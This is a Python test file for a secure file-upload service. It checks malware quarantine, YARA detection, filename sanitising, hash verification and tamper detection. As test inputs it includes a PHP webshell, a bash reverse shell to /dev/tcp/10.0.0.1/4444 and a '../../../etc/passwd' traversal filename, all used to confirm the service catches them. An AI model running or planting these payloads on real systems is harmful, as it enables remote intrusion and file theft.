import hashlib

from .conftest import EICAR


def upload(client, name, data, **form):
    return client.post("/upload", files={"file": (name, data, "application/octet-stream")}, data=form)


def test_health_and_ready(client):
    assert client.get("/health").json() == {"status": "ok"}
    r = client.get("/ready").json()
    assert r["checks"]["database"] is True
    assert r["checks"]["yara"] is True


def test_upload_list_download_roundtrip(client):
    data = b"hello secure world\n" * 100
    r = upload(client, "hello.txt", data)
    assert r.status_code == 201, r.text
    body = r.json()
    assert body["sha256"] == hashlib.sha256(data).hexdigest()
    assert body["size"] == len(data)
    assert body["scan_status"] == "clean"
    assert body["quarantined"] is False

    files = client.get("/files").json()
    assert [f["filename"] for f in files] == ["hello.txt"]

    d = client.get(f"/download/{body['id']}")
    assert d.status_code == 200
    assert d.content == data
    assert d.headers["x-file-sha256"] == body["sha256"]
    assert 'filename="hello.txt"' in d.headers["content-disposition"]
    assert client.get(f"/files/{body['id']}").json()["download_count"] == 1


def test_eicar_is_quarantined_by_hash_and_yara(client):
    r = upload(client, "eicar.com", EICAR)
    assert r.status_code == 201
    body = r.json()
    assert body["quarantined"] is True
    assert body["scan_status"] == "infected"
    engines = {e["engine"]: e["status"] for e in body["scan"]["engines"]}
    assert engines["hash"] == "infected"
    assert engines["yara"] == "infected"
    # file is moved out of the serving directory
    assert not list(client.settings.storage_dir.iterdir())
    assert len(list(client.settings.quarantine_dir.iterdir())) == 1
    assert client.get(f"/download/{body['id']}").status_code == 403


def test_yara_detects_webshell(client):
    shell = b"<?php echo 'hi'; system($_GET['cmd']); ?>"
    body = upload(client, "img.php", shell).json()
    assert body["quarantined"] is True
    assert body["scan_engine"] == "yara"
    assert "PHP_Webshell_Generic" in body["scan_details"]


def test_yara_detects_reverse_shell(client):
    body = upload(client, "x.sh", b"#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n").json()
    assert body["quarantined"] is True
    assert "Linux_Reverse_Shell" in body["scan_details"]


def test_path_traversal_filename_is_sanitized(client):
    body = upload(client, "../../../etc/passwd", b"root:x:0:0").json()
    assert body["filename"] == "passwd"
    stored = list(client.settings.storage_dir.iterdir())
    assert len(stored) == 1 and stored[0].parent == client.settings.storage_dir


def test_expected_sha256_mismatch_rejected(client):
    r = upload(client, "a.txt", b"abc", expected_sha256="0" * 64)
    assert r.status_code == 400
    assert client.get("/files").json() == []
    ok = upload(client, "a.txt", b"abc", expected_sha256=hashlib.sha256(b"abc").hexdigest())
    assert ok.status_code == 201


def test_invalid_expected_sha256(client):
    assert upload(client, "a.txt", b"abc", expected_sha256="nothex").status_code == 422


def test_too_large_rejected(client):
    r = upload(client, "big.bin", b"\0" * (1024 * 1024 + 1))
    assert r.status_code == 413
    assert not list(client.settings.storage_dir.iterdir())


def test_empty_file_rejected(client):
    assert upload(client, "empty.txt", b"").status_code == 400


def test_tampered_file_detected(client):
    body = upload(client, "doc.txt", b"original content").json()
    stored = next(client.settings.storage_dir.iterdir())
    stored.write_bytes(b"tampered content")

    v = client.post(f"/files/{body['id']}/verify").json()
    assert v["intact"] is False
    assert client.get(f"/download/{body['id']}").status_code == 409


def test_verify_intact(client):
    body = upload(client, "doc.txt", b"original content").json()
    v = client.post(f"/files/{body['id']}/verify").json()
    assert v["intact"] is True


def test_delete(client):
    body = upload(client, "doc.txt", b"bye").json()
    assert client.delete(f"/files/{body['id']}").status_code == 204
    assert client.get(f"/files/{body['id']}").status_code == 404
    assert not list(client.settings.storage_dir.iterdir())


def test_not_found(client):
    assert client.get("/download/999").status_code == 404
    assert client.get("/files/999").status_code == 404


def test_metrics_exposed(client):
    upload(client, "eicar.com", EICAR)
    text = client.get("/metrics").text
    assert 'sft_uploads_total{status="quarantined"}' in text
    assert 'sft_threats_detected_total{engine="yara"}' in text
    assert "sft_scan_duration_seconds_bucket" in text


def test_security_headers(client):
    h = client.get("/health").headers
    assert h["x-content-type-options"] == "nosniff"
    assert h["x-frame-options"] == "DENY"
